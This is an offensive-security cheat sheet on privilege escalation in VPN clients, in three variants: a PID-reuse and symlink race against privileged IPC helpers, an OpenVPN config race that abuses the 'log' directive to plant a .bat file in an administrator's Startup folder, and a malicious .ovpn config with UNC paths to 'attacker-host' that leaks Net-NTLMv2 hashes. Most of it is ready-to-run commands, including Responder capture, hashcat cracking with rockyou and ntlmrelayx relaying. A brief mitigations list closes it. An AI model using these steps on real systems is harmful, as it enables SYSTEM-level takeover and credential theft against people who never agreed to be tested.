# VPN Client Local Privilege Escalation

VPN clients split into unprivileged user-space client + privileged helper (root/SYSTEM) → IPC channel vulns. Two classes: PID/path-based IPC auth bypass (TOCTOU race); OpenVPN config validation race → arb file write as SYSTEM + UNC path → Net-NTLMv2 hash leak.

## Indicators

- VPN split into user-space process + root/SYSTEM helper over Unix sockets, named pipes, D-Bus, or XPC
- IPC caller auth using PID (racy — PIDs reusable) or file path (symlink swap)
- OpenVPN-wrapper: privileged SYSTEM service validates config before passing to OpenVPN, w/ measurable time gap between validation + execution
- Config validation service does `File.Open` on directive argument values (`auth-user-pass`, `ca`) w/o filtering UNC paths
- `--script-security 1` in place (prevents script exec but not `log` directive file write)
- Config file user-writable between validation + consumption

---

## Variant 1: PID Reuse + Symlink Race (Generic IPC Auth Bypass)

```bash
find / -perm /4000 -o -perm /2000 2>/dev/null
ps aux | grep root
ss -lx | grep -i vpn && ls -la /var/run/*.sock
busctl list  # D-Bus (Linux)
find / -name "*.xpc" 2>/dev/null  # XPC (macOS)
strings /usr/lib/vpn-helper | grep -i "pid\|proc\|getpid"
```

Chain:
1. Spawn child at trusted path helper expects
2. Send IPC request w/ child's PID
3. Kill child + replace binary/path w/ malicious one before helper acts
4. Helper validates path → sees replaced trusted binary → executes attacker-controlled op as root

| Pattern | Description |
|---|---|
| PID-based caller auth | Racy — bypassable via PID reuse or symlink swap |
| Insecure temp file | World-writable config files allow injection before helper reads |
| Command injection in config | DNS/route params in `system("resolvconf -u " + dns)` |
| Writable helper binary path | Weak install dir perms → replace helper binary |

---

## Variant 2: OpenVPN Config Validation Race — Arb File Write as SYSTEM

Time gap between validation success + OpenVPN `open()` on config. Config user-writable during window → inject `log <path>` directive after validation passes.

OpenVPN `log` directive writes log output to arbitrary path — including admin Startup folder → `.bat` = code exec on next login.

```powershell
$configPath = "C:\Users\<user>\AppData\Roaming\<VPNClient>\OpenVpnData\config.ovpn"
$logPath = "C:\Users\<admin>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\evil.bat"

# Monitor service log for validation success event, then inject:
Add-Content $configPath "log $logPath"
# OpenVPN writes startup log to $logPath

# Confirm payload landed
ls "C:\Users\<admin>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\"
```

```bash
# Identify services
sc query type= service state= all | findstr /i "vpn openvpn"
wmic service where "PathName like '%vpn%'" get Name,PathName,StartMode
sc qc AWSVPNClient | findstr "SYSTEM"

# Measure race window
strace -e trace=openat -p $(pgrep vpn-service) 2>&1 | grep "config.ovpn"
```

---

## Variant 3: UNC Path in Config Directives — Net-NTLMv2 Hash Leak

SYSTEM validation service does `File.Open` on directive paths → supply UNC → SYSTEM initiates SMB to attacker → leaks Net-NTLMv2 hash. Occurs during config import, not VPN connection.

```text
# Malicious .ovpn config
client
dev tun
proto udp
remote vpn.example.com 443
auth-user-pass \\attacker-host\share\creds.txt
ca \\attacker-host\share\ca.crt
```

```bash
sudo responder -I eth0 -wrf
# Import config on victim → SYSTEM connects to attacker SMB → NTLMv2 captured

hashcat -m 5600 captured_hash.txt wordlist.txt
hashcat -a 0 -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
impacket-ntlmrelayx -t smb://<target_ip> -smb2support

# Probe
sudo tcpdump -i eth0 port 445 -n
reg query "HKLM\SOFTWARE\Amazon\AWS VPN Client" 2>nul
```

---

## Key Takeaways

- PID-based IPC auth racy — PIDs reusable; window between "resolve PID to path" + "act on request" always exploitable; use cryptographic caller identity (macOS Mach send rights, code signing via `SecCodeCheckValidity`, shared secret tokens)
- Config validation services leaving files user-writable between validation + consumption = TOCTOU by design — atomic validate-and-consume (pass FD not path) eliminates race
- Any SYSTEM service calling `File.Open` on user-supplied paths w/o filtering UNC → SMB auth to attacker; applies broadly beyond VPN clients
- `log` directive in OpenVPN + SYSTEM exec = write primitive w/o `--script-security 2`, not blocked by `--script-security 1`
- Mitigations: eliminate race window; restrict UNC path resolution (Windows Firewall outbound rules, LanmanWorkstation restrictions); least-privilege IPC w/ parameterized ops
